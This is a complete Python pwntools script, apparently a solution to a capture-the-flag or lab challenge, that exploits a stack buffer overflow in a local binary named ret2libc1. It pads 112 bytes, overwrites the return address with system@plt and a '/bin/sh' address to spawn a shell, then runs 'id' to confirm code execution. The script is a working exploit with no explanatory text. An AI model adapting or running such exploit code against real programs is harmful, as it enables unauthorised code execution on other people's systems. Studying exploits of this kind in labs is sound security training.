#!/usr/bin/env python3
from pwn import *
import time

context(arch="i386", os="linux", log_level="info")

OFFSET = 112
SYSTEM_PLT = 0x08048460
BIN_SH = 0x08048720

payload = b"A" * OFFSET
payload += p32(SYSTEM_PLT) + p32(0xDEADBEEF) + p32(BIN_SH)

p = process("../run/ret2libc1")
p.recvuntil(b">_<")
p.sendline(payload)
time.sleep(0.8)
p.sendline(b"echo RET2LIBC1_OK; id; exit")
print(p.recvall(timeout=3).decode(errors="replace"))
